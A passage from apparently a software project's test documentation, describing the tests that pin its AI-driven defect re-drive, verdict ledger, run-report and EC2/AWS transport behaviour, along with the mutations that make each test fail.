- a reported row in the group: it is the one row, and the set-asides' `yes`
  adds none;
- that group left open: its open entry's `same_as` is the reported row's
  key, so the operator's `yes` adds no refused row beside it;
- a group reaching `defect-1` through `prs-1`: the link is every member's;
  one question; `no` takes the standing defect out, and `yes` keeps exactly
  that row;
- `_restatement_groups`, `_restatement_owner` and `_restatement_issues` on
  values: a chain to a standing defect, a cycle, a self-link and an unknown
  id.

On origin/main 8843ee997 (with this file copied in), all 9 tests fail. Main
rejects an answer naming a candidate as no answer, and with nothing
standing it never asks the judge. Each code change undone fails at least
one test:
- the owner skip in `_adjudicate_set_asides`: seven fail;
- the judge asked only with standing defects: five fail;
- the reported row's key left out of the open entry's `same_as`
  (`_grouped_reported_keys`): one fails.

### Every row the pass adds is asked too (#1007)

`tests/test_final_pass_rows_asked_first.py` pins DESIGN §9 *Every row the
pass adds is asked too*. Real path: `_run_pr_review`,
`_run_final_conformance`, `_pass_round_restatements`, `_restatement_links`,
`_adjudicate_set_asides`, `_stop_for_intent_questions` and
`_apply_set_aside_answers`, on the `tests/test_intent_resolver.py` world
(real git, State, run repository); only `claude_p` is stubbed. The first
review reports one defect twice (`pr-0`, `pr-1`, item 0, `src.py:1-2`).
Paths covered:
- the round reports the defect and sets both findings aside, and the judge
  (sid `restatement_judge-final-r0`) names both the reported row: one row in
  `_final.residual_defects`, the reported one, carrying item 0 from the
  findings; the resolver is never asked;
- no reported row, `pr-1` named the same defect as `pr-0`: one refused row
  of `pr-0`, one resolver call, one question;
- a reported row the round fixed is no candidate: one candidate, no judge
  call, and the set-aside's refused row stays;
- an incomplete judge answer: every row kept (the reported row and both
  refused rows);
- after the pass: both set-asides open, the operator answers `yes` to both;
  the judge (sid `restatement_judge-answers`) names one the recorded
  `defect-0` and the other that one: no row added, both `driven`; named only
  one another: one refused row (`pr-0`'s). The apply runs twice (idempotent);
- `_fill_group_anchors` and `_group_member_locations` on values whose
  members disagree: a row with no file takes the first member's file with
  that member's lines (its stale `line_end` dropped); item and contract come
  from the first member with each; an anchor the row has is never replaced;
  an unknown id or an out-of-range `reported-<i>` is skipped.

On origin/main cdf9e2406 (with the file copied in, before the value test was
added), 5 of the 6 tests then in it fail; the fixed-row test passes there
because main never groups rows. Each change undone fails at least one test:
the pass round's judgment, three; the after-pass judgment together with the
fixed-row exclusion, three (one each of those paths); the anchor fill in the
pass, one; the stale lines kept, or an item the row has replaced, the value
test.
The re-decision counts in `tests/test_new_rows_of_one_defect_one_row.py`,
`tests/test_set_aside_restating_standing_defect_one_row.py` and
`tests/test_unanswered_finding_is_a_defect.py` count only sid
`restatement_judge` (the pass's calls have their own), and a reported group
lead's re-decision row carries its group's item 0.

### A defect the re-decision finds is driven while budget remains (#608)

`tests/test_redecided_defects_are_redriven.py` pins DESIGN §8 *Delivery
re-drive* rules 1 and 8 and §9 *Where it runs, and what it starts from*: the
re-decision is the re-drive's judgment of solution defects, at its start and
after each pass. Real path: `_run_pr_review`, `_run_final_conformance`,
`_run_delivery_redrive` with the real `_redecide_final_defects` inside it,
then the finalize tail (`_redecide_final_defects`, `_run_shipping_pr_review`,
`_decide_outcome`), on the `tests/test_delivery_redrive.py` `World`; only
`claude_p` is stubbed (the reviewer returns a queue, the conformer reports
what it is shown and the checkout still holds, the implementer fixes what its
note names). Paths covered: the audit's shape — a clean pass, a later step
moves the tree, only the review of that tree finds a defect — is driven at
the re-drive's start, not left for the outcome, and the run is `done`; a fix
of the pass's defect that leaves a new one, found only by the judgment of the
tree the pass leaves, is driven in another pass (never handed, so rule 8's
re-entry), and the run is `done`; a handed defect the next judgment reports
again is open again (`defects_driven`) but grants no further pass, and the
run is `unconverged` on it after one hand. On origin/main the first two fail
(0 and 1 re-drive calls) and the third fails on the missing `defects_handed`;
removing the re-drive's two `judge_defects()` calls fails all three, and
making `_redrive_never_handed` ignore defect notes fails the second.

### A rollback is no verdict on a defect (#882)

`tests/test_defect_rollback_is_no_verdict.py` (6 tests) pins DESIGN §8
*Delivery re-drive* rule 8 *A rollback is no verdict on a defect* and §9
*Where it runs, and what it starts from* (each re-decision's record). Real
path, on the `tests/test_redecided_defects_are_redriven.py` harness
(`_run_pr_review`, `_run_final_conformance`, the real `_run_delivery_redrive`
with its real clean-tree gate and rollback, then the finalize tail), only
`claude_p` stubbed, `subtask_redrive_rounds` 1. Paths covered: the one group
handed a defect leaves its tree unclean and is rolled back; the defect is
driven again (`extra_swing`), its note carries `previous_rollback` (the
undone change's `git diff` and why), and no solution defect is left; both
attempts rolled back spend the key after exactly two drives, `unconverged`;
`_redrive_defect_rollback_reprieve` reprieves a key once, reads only defect
notes, and records a replayed `(round, group)` once; a re-decision after a
step that followed the re-drive records `why`, `moved_by` and
`new_defects` on `_shipped` and in `conformance._redecisions`;
`_redecision_moved_by` names each step. On origin/main all fail (the real
path drives the defect once); with the reprieve's key removal disabled, 3 of
the first 5 fail. Since #980 that `_redecisions` row also carries
`introduced_by` (`{}` there: a step after the re-drive wrote the defect).

### A held-back round rolled back after fixing its cases is not spent (#1017)

`tests/test_held_round_rollback_not_spent.py` (5 tests) pins DESIGN §8
*Delivery re-drive* rule 6 (and rule 8 *A fix that passed is not a fix that
did not pass*). Real path: the real `_run_delivery_redrive` over
`tests/test_delivery_redrive.py`'s World with four sets (sets 3 and 4 held
back), with only that World's own stubs (`claude_p`, set evaluation read
from `src/a.ts`, test IDs, CI parity), plus — for the flip — the item re-reads,
the probe run (`_probe_flip_culprit`) and the ratchet. Paths covered: a held
round whose commit fixed both held-back cases and broke a control is rolled
back, recorded in `held_rollback_passes`, and a third round runs held again
with `PREVIOUS HELD-BACK FIX:` naming `git diff <pre_sha> <commit>` and the
reason, never the held-back file, and ships with every set passing; a
second such rollback (a different harm, so no rule-5 conflict stops the set
on its own) spends the round; a held round that fixed no held-back case
stays spent; a kept held round the real `roll_back_flips` undoes (the
b15-901 shape) runs again; `_redrive_held_rollback_reprieve` counts by
round and records a replayed `(round, group)` once. On origin/main 4 of 5
fail (no further held round; the helper does not exist), all but the
stays-spent test. Mutations: the reprieve made
a no-op fails 4 of 5 (the stays-spent test holds by design); reprieving on
every rollback fails 2; removing the `roll_back_kept_from` call fails the
flip test.

### A kept round's commit is the re-drive's after a resume (#994)

`tests/test_moved_by_across_a_resume.py` (1 test) pins DESIGN §9 *Where it
runs, and what it starts from*: which step moved the branch is a fact about
the commit. Real path on the `tests/test_redecided_defects_are_redriven.py`
harness: `_run_final_conformance`, a first `_run_delivery_redrive` stopped
right after round 1 is kept, then the resume's real `_run_delivery_redrive`,
whose `start_sha` is round 1's commit. The re-decision of that commit records
`moved_by` "the delivery re-drive" beside the `introduced_by` naming round 1.
On origin/main it recorded "a step before the delivery re-drive". The unit
cases added to `tests/test_defect_rollback_is_no_verdict.py::
test_moved_by_names_the_step` cover a kept and a rolled-back group whose
`post_sha` is the call's `start_sha`.

### A defect a kept fix wrote is handed with that fix (#980)

`tests/test_introduced_defect_carries_its_fix.py` (3 tests) pins DESIGN §8
*Delivery re-drive* rule 1 *A defect a kept fix wrote is handed with that
fix*. Real path, on the `tests/test_redecided_defects_are_redriven.py`
harness, only `claude_p` stubbed. Paths covered: round 1's kept commit fixes
LATE and writes NEW; the judgment after it clears LATE
(`delivery_redrive.defects_cleared`), records round 1 as NEW's author
(`defects_introduced`, and `introduced_by` in `conformance._redecisions`),
and round 2's NEW entry carries round 1's real `git diff` range with LATE's
case in `keep_fixed`, plus the `INTRODUCED BY:` paragraph; a new defect in
a line the pass wrote, which no kept group wrote, carries none (every
`introduced_by` is `{}`); `_redrive_defect_introducers` drops a group rolled
back since. On origin/main all 3 fail (the missing `defects_cleared`, an
absent `introduced_by`, the missing helper). With the blame in
`_redrive_defect_introduced_by` disabled, 1 of the 3 fails, and so does
`tests/test_refound_defect_carries_its_attempts.py`'s first test (its NEW,
written by round 1's kept commit, now carries that author with an empty
`keep_fixed`); with `open_defects()`'s attachment disabled, 1 of the 3
fails.

### A defect a kept fix wrote carries the items that fix made hold (#1034)

`tests/test_defect_keeps_items_its_lines_made_hold.py` (6 tests) pins DESIGN
§8 *Delivery re-drive* rule 1's `keep_items` and the defect-against-probe
trade of rule 5. Paths covered:
- **Recording `keep_items`.** On the #980 harness (real git and State, run
  repository, `_run_final_conformance` and `_run_delivery_redrive`, only
  `claude_p` stubbed), round 1's kept commit writes NEW's line and its
  `probes_after` reads item 0 `pass`. That harness has no runner for a
  probe, so its worker stub stands in for the probe measurement by writing
  `probes_after` on round 1's entry. The judgment records `keep_items` [0] in
  `defects_introduced` and in the re-decision's `introduced_by`. Round 2's
  NEW entry carries item 0's words, with a `KEEP ITEMS:` paragraph after
  `INTRODUCED BY:`.
- **Blame and `probes_after`.** `_redrive_defect_introduced_by` on the real
  run repository gives `keep_items` [0] for `{"0": "pass", "1": "fail"}`,
  and none when the probe still fails.
- **The note.** `_redrive_defect_keep_items` and `_redrive_note` give the
  exact `keep_items` entry, with its passing probe as `keep_passing`.
- **The self-check.** The real self-check command, given
  `_redrive_keep_probe_sets`' control set, fails on the probe on a tree with
  the item's behaviour undone and passes with it kept. The set reads no
  `probes`, and a file the group's own probe places is not placed twice.
- **The conflict.** `_redrive_defect_probe_pairs` pairs a defect only with
  a flipped probe of its keep item. `_redrive_defect_conflicts` records the
  first meeting as a trade pair. The second is a rule 5 `conflicts` entry
  naming the defect and the probe's case, and `_redrive_conflicted` holds
  the defect. A third meeting adds nothing.
- **Wiring.** The call sites in `_run_delivery_redrive` and
  `_redrive_group_verdict` are pinned by source text only: driving a group's
  own rollback for a flipped watched probe needs a probe runner this harness
  lacks.

On origin/main all 6 fail. Each of 7 mutants fails exactly one test:
- `keep_items` always empty;
- the note's `keep_items` not rendered;
- a keep set indexed as a probe (`probe-i<k>`);
- a conflict on the first meeting;
- the reprieve given to a conflicted defect;
- no probe key paired;
- `open_defects()` not attaching `keep_items`.

The shape change adds `"keep_items": []` to 3 exact-equality assertions in
`tests/test_introduced_defect_carries_its_fix.py` and 1 in
`tests/test_moved_by_across_a_resume.py`.

### A defect in a kept round's own lines is that round's continuation (#1033)

`tests/test_redrive_defect_continuation.py` (5 tests) pins DESIGN §8
*Delivery re-drive* rule 8 *A defect in a kept round's own lines is that
round's continuation, not a first attempt*. Real path, on the
`tests/test_redecided_defects_are_redriven.py` harness (the real
`_run_final_conformance` and `_run_delivery_redrive` with the real
re-decision), only `claude_p` stubbed: round 1's kept commit fixes LATE and
writes NEW, which the judgment after it reports with `introduced_by` naming
round 1. With one round per owner NEW is not driven (one round, no
`extra_swing`, `redrive_rounds` stays at the cap, NEW stays on the tree that
ships); with two, the pass re-enters and drives it as an ordinary round; a
defect no kept round wrote, its owner's counter spent, still gets its swing,
and `swing_basis` names it on the group and on the round's `begin` event in
`rounds.ndjson`. Unit tests pin `_redrive_swing_basis` and
`_redrive_continuation_open` (the authoring group's members' counters). On
origin/main 4 of the 5 fail (the cap-1 run drives NEW as round 2's
`extra_swing`; no `swing_basis`; the two missing helpers); the cap-2 control
passes there. With the `introduced_by` exclusion undone, 2 fail (the cap-1
run and the basis unit test); with the continuation re-entry undone, the
cap-2 test fails, and so do 2 of `tests/test_introduced_defect_carries_its_fix.py`'s
tests and 1 of `tests/test_defect_keeps_items_its_lines_made_hold.py`'s (round 2
never runs).

### A re-decision's own change is handed on (#964)

`tests/test_redecision_change_is_handed.py` (4 tests) pins DESIGN §8
*Delivery re-drive* rule 8 *A re-decision's own change is handed on* and §9
(what the re-decision's round changed is kept, never shipped). Real path, on
the `tests/test_redecided_defects_are_redriven.py` harness (the real
`_run_final_conformance` and `_run_delivery_redrive` with the real
re-decision inside it), only `claude_p` stubbed. Paths covered: the
re-decision's conformer edits its checkout and reports the defect fixed;
`_redecisions[0].change` holds a commit of the judged tree whose diff in the
run repository is that edit, the re-drive implementer's note carries exactly
`{read_it: "git diff <pre> <commit>", reported_fixed: true}`, that command
succeeds in the implementer's own tree, the group records
`redecision_changes`, and the edit never ships; a fixed row in other words
that the restatement judge names a standing defect for counts as fixing that
defect's key; a round that changes nothing records `change: None`, no
`change_unread`, and hands nothing; a checkout git cannot read
(`_commit_checkout_change` None) records `change: None` with
`change_unread: true` and hands nothing. On origin/main all four fail
(`KeyError: 'change'`); dropping the hand-off in `open_defects()` or
not keeping the change (`rev = ""`) each fail the first; ignoring `judged`
in `row_key` fails the second; not setting `change_unread` fails the fourth.
`tests/test_defect_rollback_is_no_verdict.py`'s pinned `_redecisions` entry
carries `change: None` (its round changes nothing).

### A re-decision's change to a run-written case is handed with that case's decision (#1006)

`tests/test_redecision_run_case_change_is_handed.py` (6 tests) pins DESIGN
§8 *Delivery re-drive* rule 8 *A re-decision's change to a run-written case
is handed with that case's decision*. Real path, on the same harness as
#964's file (the real `_run_final_conformance` and `_run_delivery_redrive`
with the real re-decision inside it), only `claude_p` stubbed. The open
control is the real `_redrive_break_note` of a kept round, seeded in
`delivery_redrive.pending_controls`; the re-decision's conformer rewrites a
case of the run's test file and reports only an unrelated defect. Paths
covered, parametrized over the case's decision (no licence, licence `yes`,
licence `no`, and settled task-required — its intent question's yes): the
re-decision's `residual` holds only the unrelated key and its `change.fixed`
is empty, yet the control entry in the implementer's note carries exactly
`[{read_it: "git diff <pre> <commit>", case_decision: undecided |
change_to_agree | keep_what_it_asserts, contradicts_decision}]`, the
`RE-DECISION CHANGE TO A RUN-WRITTEN CASE:` paragraph is present, the
command succeeds in the implementer's own tree and shows the case's
rewrite, the group records the commit, the persisted control note is
unchanged and the rewrite never ships. A fifth test: a rewrite of another
case of the same file is not handed with the control. A sixth pins
`_redrive_break_note`'s `run_case` values: the file alone with no
decision, a licence's `intent_qid`/`intent_decision`, a settled `form: run`
verdict's `intent_qid` with `yes`, and none for a base test's case, settled
or not. On origin/main the four parametrized tests and the sixth fail and the
fifth passes; disabling the group-start hand-on fails the four parametrized
ones; dropping the `_unchanged_case_ids` check (any change to the file counts)
fails the fifth; dropping the settled branch fails the settled variant and
the sixth.
`tests/test_redrive_run_written_contradiction.py`'s
`test_a_run_written_break_note_is_never_an_existing_test` passes
`run_written` as `{id: file}` and pins `run_case: {file}` on the note, and no
`run_case` on an existing test's.

### The PR's conformance notes are the judgment the outcome reads (#676)

`tests/test_pr_writer_reads_the_shipped_conformance.py` (5 tests) pins
DESIGN §9 final-tree pass, *Every test outcome the PR states was measured on
the tree that ships*: the real `_final_conformance_payload` reads the record
`_final_defects_record` names, the one the outcome reads. Paths covered: the
pass's `_final` of an earlier tree and a re-decision `_shipped` of the tree
that ships give that re-decision's residuals and failed axes, with none of
the pass's warnings; a crashed `_shipped` falls back to a `_final` of the
tree that ships, and to nothing when `_final` is of another tree; a
`_shipped` of an earlier tree is left out; a clean `_shipped` says nothing
although the pass had residuals. On origin/main 2 of 5 fail (the moved tree
and the clean re-decision); with the payload reading `_final` directly again,
the same 2 fail.

### A resolver quote out of an embedded diff verifies (#596)

Two tests in `tests/test_intent_resolver.py` pin DESIGN §11's quote check
for the `intent_resolver`: a unified diff's `+`/`-`/space column is its
format, not its content. `test_a_quote_spanning_lines_of_a_diff_in_the_task_settles`
drives the real `resolve_intent_conflict` (real git, State and checkout;
only `claude_p` stubbed) on a task that pastes a diff, with a settled
verdict whose task quote spans two of its `+` lines without that column:
every evidence item's `ok` is the expected value, the verdict is trusted
and the question is decided `yes`. `test_a_diffs_markers_are_dropped_only_inside_its_hunks`
checks that this does not loosen the check: after the diff's closing fence,
two `- ` bullets keep their column, so a quote joining them without it
fails; a quote that skips a hunk's lines fails; and a referenced report
holding the same diff verifies the same quote. On origin/main both fail;
with `_intent_quote_holds` matching the raw text only, both fail; with the
column stripped from every line rather than only hunk lines, the second
fails.

### A quote that fails verification goes back to its worker (#747)

`tests/test_intent_quote_feedback.py` pins DESIGN §8 *A check that decides
whether an output is used runs in its loop* for the `intent_resolver` and the
`plan_item_checker`, driving the real `_plan_intent_check` (real git, State
and checkout, real quote verification; only `claude_p` stubbed). A settled
`no` whose task quote carries a stray backtick is re-asked once with an
`UNVERIFIED_QUOTE` finding naming that quote and its locator (and not the
code quote that held); the corrected answer is trusted and decides, so
nothing is asked. A resolver repeating the failing quote stops at the second
call and stays untrusted, asked as before; an unsettled verdict with a
failing quote is asked once; a settled web-only verdict is re-asked with
`NO_CHECKABLE_QUOTE`. A plan conflict with a mis-copied plan quote is sent
back named and the corrected conflict is kept; repeated, it is dropped. One
unit test ties `_intent_verdict_trusted` / `_verify_plan_conflict` to the
emptiness of `_intent_evidence_issues` / `_plan_conflict_issues`.
`tests/test_intent_resolver.py::test_a_settled_yes_amends_the_spec_the_implementer_reads`
now expects the checker's second call, carrying the finding for its
fixture's misquoted conflict. On origin/main 6 of the 7 new tests fail (the
unsettled case passes by design); with the two loop checks reverted and the
helpers kept, 5 new tests and the updated one fail.

### Delivery verdict is of the tree that ships

`tests/test_delivery_verdict_tree.py` pins DESIGN §6 *Every statement
about the result is keyed to the commit it was made on*: whatever
delivery verdict stands in `delivery_gate` is of `_shipping_tree`, or no
verdict stands, and `_decide_outcome` never gives the reason that the
required items were "not read on the tree that ships". It drives the real
`_resolve_in_flight_redrive`, `_run_delivery_detection`,
`_run_delivery_redrive`, `_acceptance_item_flips`,
`_delivery_latest_verdict` and `_decide_outcome` over a real run repo and
staging (the `Replay` harness of
`tests/test_met_items_refalsified_after_kept_rounds.py`); only `claude_p`
(and the judge in some cases) is scripted. Paths covered:
- a plain run whose kept group leaves an item unverified, with the read on
  HEAD failing (the verdict is dropped in its own words) and succeeding
  (the item is no longer listed unverified);
- a pass that raises mid-group, through `_settle_delivery_verdict`: with
  no record of the group's commit, the round is rolled back to its
  `pre_sha` and nothing is read on the half-done commit; with its commit on
  record, the group is finished from the record (#703) and nothing is read
  while it is still in flight;
- detection that cannot judge the moved head;
- `_acceptance_item_flips` returning early on a moved head (re-read and
  re-stamped).

Both `_settle_delivery_verdict` cases fail with their fix removed (no
in-flight resolution; no `unverified` clear). Resume rolling back an
in-flight round before any judge is pinned through the real `_run_phases` in
`tests/test_resume_interrupted_redrive.py`.

### Every verdict is an event in the verdict ledger (#713, #715)

`tests/test_verdict_ledger.py` (19 tests) pins DESIGN §14 *The verdict
ledger*: every verdict a `State.save()` persists is one `verdicts.ndjson`
event, and the ledger's fold (`_fold_verdict_ledger`) equals the projection
of what `state.json` holds. It drives the real `_redrive_apply_item_verdicts`,
`_ratchet_mark_unverified`, `_settle_already_satisfied`, `_finish_no_work_run`
and `_capture_call` on a real `State`, and asserts each event's values. Paths
covered: the first save's events with their checks, commit, tree and
evidence; a save changing no verdict appends nothing; a re-drive re-read
linked to its re-judge's calls (and not to an unrelated call before it) and
to its round, and the ratchet's downgrade credited to `delivery_ratchet` on
its commit with no calls; the
same verdict on another tree; a dropped final verdict as a null event; a
satisfied subtask and a plan-time drop with their evidence; each decider of a
run-level no work, through `_finish_no_work_run`, and a later dispute; a row
with no verdict yet is never an event; a resume that continues the ledger and
records the launcher's `accept-blocked` and `accept-integration`, applied to
`state.json` outside any `State`. On origin/main all 11 fail (no ledger). With the save hook removed
all 11 fail; with the call link removed 1 fails; seeded from `state.json`
instead of the ledger 9 fail; without the null-verdict skip 1 fails.

#715 made each event name the calls that reached it (`_calls_collected`,
a `ContextVar` scope `_capture_call` appends to) and added the detection
passes (`item:<n>:before`/`:after`), the satisfied probe (`satisfied:<id>`)
and the integration judge (`integration:<id>`) as entries. Eight more
tests: the real `claude_p` (`_invoke` stubbed) fills exactly its scope,
nested and gathered; the real `_filter_satisfied_subtasks` gives each of two
concurrent probes its own call and base; the real `_delivery_judge_unmet`
puts the calls `calls.ndjson` holds on the item's detail and the
`item:0:after` event; both passes' readings, each on its own commit; a
re-check's own commit, tree and calls; a final verdict's judge-then-falsifier
call order; a judge's acceptance is not credited to the operator; and the
real `_run_integration_judge_gate` (reject, repair, re-judge) names the first
judge call on the rejection and the re-judge's on the acceptance. On
origin/main 10 of the 19 fail (the 8 new and the 2 whose contract changed).
Mutations: without the scope append 4 fail; without the pass entries 2;
without the satisfied/integration entries 4; without the ratchet branch 1;
without the integration judge's `call_ids` 1; operator credit on `accepted`
instead of `accepted_at` 1; without the re-check's tree the producer stamps
in `tests/test_recheck_keeps_judge_parts.py` (1) and
`tests/test_crashed_rejudge_reads_nothing.py` (2) fail.

### A settlement in code is a check, recorded where the verdict is (#827)

`tests/test_code_settlement_in_ledger.py` (4 tests) pins DESIGN §8 *A
settlement in code is a check, and it is recorded where the verdict is*.
Measured (0.113.139): three "`<command>` passes" items settled met by exit
code on the shipped commit had rows with no judge and no falsifier, ledger
events with `checks: []` and `evidence: {}`, and
`met_read_on_shipped_tree: false` in the run report. The tests drive the
real `_run_delivery_detection` over a real git repository — the
`untouched_paths` item through `_d1_untouched_verdict`, two `passing_command`
items (exit 0 and exit 1) through `_passing_command_verdict` with `_ci_run`
running the command for real — then `State.save()`'s ledger,
`_fold_verdict_ledger` and `_report_items`; only `claude_p`, `_ci_worktree`
and `_ci_prepare` are stubbed. Paths: detection with the judge running and
with every attempt crashing (one parametrized test) writes each row's
`code_settlement` and folds to `checks == ["passing_command"]` /
`["untouched_paths"]` on the head commit and final tree, with the command,
exit code, source and run label (or the paths, base and files) as evidence,
and `met_read_on_shipped_tree: true`; a real `_delivery_judge_unmet` pass's
`_delivery_judged_record` keeps its `code_settlements` and
`_verdict_pass_entries` reads each as settled by that check; a real
`_redrive_recheck_items` + `_redrive_apply_item_verdicts` stamps the
re-read's settlement in `redrive_recheck`, folding to `["redrive_recheck",
"passing_command"]`. On origin/main all 4 fail. With the `_verdict_checks`
branch removed 3 fail; with the detection row's write removed 2 fail.

### Every run leaves one report, derived from its records (#717)

`tests/test_run_report.py` (11 tests) pins DESIGN §14 *Every run leaves one
report, derived from its records*. Three drive the real `main()` (with
`_orchestrate` stubbed, through `tests/test_main_exception_arms.py`'s
`_run_main`) to a `die()`, a completion, an unhandled exception and a pause,
with the streams made by their real writers (`State.save()`,
`_record_command`, `_capture_call`). Each asserts the report's values:
status, exit code, outcome, versions, item verdicts, redundant seconds, calls
and the classifier's no-work verdict. The `die()` case also re-derives the
report and asserts it equals the file. The other eight cover:
- `met_read_on_shipped_tree` against a real run repository: an item read only
  on an older tree, one read on the shipped tree by a detection pass that
  names only the commit, and a ratchet take-back that reads nothing;
- the repository the state names, not the process's alias;
- the round ledger's outcomes (kept, rolled back, interrupted, open, kept and
  undone later) and rounds per item;
- rounds per item from the verdict ledger when no round ledger exists;
- redundant command time: same identity on the same clean tree, asked or not, a
  dirty or another tree excluded, and held-out runs told apart by placed
  content;
- a subtask dropped before it ran (as already satisfied) in `no_work`, with
  its evidence, and one that only ran or that only the operator accepted
  left out;
- absent streams reported as `absent`;
- the source rule: one writer, called only by `_records_the_run_death`.

On origin/main all 11 fail. Mutations: no writer call in the exit owner →
4 fail; the redundancy key without the tree → 1; a `met` read on any tree →
1; no undo of a kept round by a later rollback → 1; subtask drops left out
of `no_work` → 1.

### AWS credentials, EC2 preflight, and the release workflow

The standalone AWS credential/profile/region resolver
(`scripts/remote/aws-credentials.sh`, EC2 runtime) is tested in
`tests/test_aws_credentials.py` by sourcing the real script against a
fake `$HOME` with fixture `~/.aws/config`/`~/.aws/credentials`/`~/.aws/sso/cache/`
files (mirroring `tests/test_fetch_branch_sh.py`'s source-and-call
pattern): explicit env-var credentials winning over a configured SSO
profile with a valid cached token; `AWS_PROFILE` selecting a named
profile over `[default]`; region precedence (`AWS_REGION` >
`AWS_DEFAULT_REGION` > profile `region` > die-with-hint); static
credentials; both `sso_session`-reference and legacy inline SSO config;
an expired SSO cache token and a never-logged-in profile both producing
the `aws sso login --profile <p>` hint; no `~/.aws` directory at all;
`AWS_PROFILE=nonexistent` not falling back to `[default]`; and
`--profile`/`--region` CLI flags overriding env-var equivalents. Pure
file I/O — no network, no `aws` binary, no boto3. Not yet wired into the
launcher's EC2 runtime path.

The EC2 runtime's host-side preflight (`scripts/remote/ec2-lib.sh`'s
`require_aws()`, modeled on `require_flyctl()`) is tested in
`tests/test_ec2_lib_sh.py` by sourcing the real script against a stubbed
`aws` binary (mirroring `tests/test_ensure_image.py`'s stubbed-flyctl
pattern): success when `aws` is present and `aws sts
get-caller-identity` succeeds; an actionable AWS CLI v2 install hint when
absent; the `aws sso login --profile <profile>` recovery hint (reusing
`bedrock_preflight()`'s vocabulary) when credentials are unresolvable;
profile resolution precedence (`--profile`, `LEERIE_AWS_PROFILE` over
`AWS_PROFILE`, `AWS_PROFILE` fallback) reflected in both the identity
call and the sso hint. Not yet wired into `RUNTIME=ec2` dispatch.

The release workflow's previously-untested embedded shell
(`.github/workflows/release.yml`) is covered in
`tests/test_release_workflow.py` against the raw YAML text (no pyyaml),
using the extract-the-real-text-at-test-time pattern from
`tests/test_config_verb.py`'s `_extract_config_arm`: a regex table (the
v0.9.62 squash-merge subject and every historical
`chore(release):` subject on `main`, run live rather than pinned to a
stale count) and structural pins that tag/release steps gate on
different `if:` conditions, the release step never references
`tagcheck`, `relcheck` exists and probes via `gh release view`, `gh
release create` carries `--verify-tag`, and a final end-state step
(gated on `success()`, not `always()`) is the job's last step and
asserts both artifacts exist.

### EC2 lifecycle: stateful stub, provisioning, and volume reaping

The resource-tracking `aws` stub state machine (`tests/ec2_stub.py`,
distinct from `test_ec2_lib_sh.py`'s argv-only `_stub_aws`) models EC2 as
a persistent state machine — `run-instances` creates a tracked instance
that `stop-instances`/`start-instances`/`terminate-instances` transition
through, `create-volume`/`delete-volume` likewise — so downstream tests
can assert on resource *leaks*, not just argv. It exposes `_stub_aws(dir)`,
`read_state(dir)`, `read_log(dir)`, and `leaked_resources(state)`.
Self-tests in `tests/test_ec2_stub.py` pin the state transitions,
`leaked_resources()` on clean/unclean teardown, multi-instance
independence, the real `aws` CLI's `--instance-ids i-1 i-2`
space-separated multi-value syntax (not a repeated flag), ordered
invocation logging, and a structural guard that the stub source contains
no networking imports (`socket`, `urllib`, `http.client`, `requests`,
`boto3`). Pure test fixture, importable ahead of the EC2 dispatch branch
landing. `ec2_stub.py` also implements `describe-instance-status`
(`InstanceStatus`/`SystemStatus` both `"ok"` for `running`,
`"initializing"` when seeded `status_ok: False`), consumed by
`wait_for_instance_ready()`'s poll-until-both-ok contract.

`scripts/remote/ec2-provision.sh` (`provision_instance()`,
`wait_for_instance_ready()`, `stop_instance()`/`terminate_instance()`,
`decide_ec2_teardown()`) is tested in `tests/test_ec2_provision.py`
against the stateful stub: required-var validation (missing
`LEERIE_EC2_AMI`/missing `aws` binary both fail closed); instance-id
export and `ec2-instance.json`/`run.json` sidecar writes on success;
id-parsing against real-shaped `run-instances` JSON; a failed create
leaking no resources and never registering the teardown trap;
`terminate_instance`'s no-op-on-empty-id idempotency; and
`decide_ec2_teardown`'s three-disposition classification (clean-exit
terminates, sync-failure leaves the instance running, SIGINT detaches,
unknown rc pauses), including `_try_fetch_state_for_ec2_teardown`
running before `terminate_instance` and teardown idempotency under
`LEERIE_TEARDOWN_DONE`.

`tests/test_ec2_volume_reaping.py` pins the EBS-volume side: DESIGN §6
"EBS volume lifecycle" case 1 (root volume only, AWS's implicit
`DeleteOnTermination=true` default) means there's no Fly-style
`destroy_volume()` reap path to test — instead this file pins the actual
leak-prevention mechanism (`run-instances` invoked with no
`--block-device-mapping`/`--block-device-mappings` override, at both
stub-argv and source-grep level against `DeleteOnTermination` appearing
in the call block), that `terminate_instance` is a true no-op on an
empty instance id, a full provision→terminate cycle leaking neither
instances nor volumes (with an explicit assertion no `create-volume`
call ever happens), and a structural regression guard that no
`destroy_volume`/`reap_volume`-shaped function exists anywhere in
`ec2-lib.sh` or `ec2-provision.sh`.
## EC2 seed-repo transport

The EC2 counterpart to `scripts/remote/seed-repo.sh` — `scripts/remote/
ec2-seed-repo.sh` (`ec2_seed_repo_clone`/`ec2_seed_repo_dirty`/
`ec2_seed_repo`, transported over `ec2-lib.sh`'s `ec2_tar_pipe`/
`ec2_remote_exec` instead of `flyctl ssh console`) is tested in two files
modeled on `tests/test_seed_repo_sh.py` + `tests/test_seed_repo_shallow_roundtrip.py`.
`tests/test_ec2_seed_repo.py` covers the transport-level contract against a
stubbed `aws` (decodes and locally executes `ec2_remote_exec`'s base64-wrapped
SSM command, rewriting `/work`/`/tmp/leerie-*` paths into the test's `dest`
dir — same technique as `test_ec2_transport.py`'s `_stub_aws_ssm`) and a
stubbed `ssh` (drains `ec2_tar_pipe`'s one-entry gzipped-tar payload for bulk
data, execs a real local `rsync --server` for rsync's `-e` transport):
preflight failures (missing instance id / ssh target / `USER_REPO` / `aws` on
PATH); a minimal repo round-trips to `/work`; both `aws` and `ssh` are
exercised and `flyctl` never appears in the transport log; `.gitignore`-
awareness plus `.claude/` force-inclusion via the rsync delta; the
`.leerie/config.toml` / `.leerie/Dockerfile` / `.leerie/.leerie-setup.sh`
whitelist (all other `.leerie/*` paths dropped); NFC-filename preservation
through a submodule bundle; and a stalled `ssh` transport (real, unstubbed
`timeout`) yielding a non-hanging failure. `tests/test_ec2_seed_repo_shallow.py`
reproduces the shallow-path host/instance commands directly (coupled to the
real script via `test_reconstruction_matches_source`, asserting the exact
clone/tar/checkout strings are present) to pin: checkout parity between the
shallow instance tree and the host tip, `.git/shallow` staying shallow,
NFC-filename survival, a fetch-back-by-branch-name round-trip whose merge-base
equals the host tip (PR-diff correctness), and `_seed_branch_shallow_safe`'s
shell-injection gate (safe vs. unsafe branch names, including the live
`__PARENT_MATERIALIZE__`/`__CLEANUP_TMP__` placeholder tokens) invoked against
the real function rather than a reproduction of it.

## EC2 seed-auth transport

The EC2 counterpart to `scripts/remote/seed-auth.sh` —
`scripts/remote/ec2-seed-auth.sh`'s `ec2_seed_auth()` — is tested in
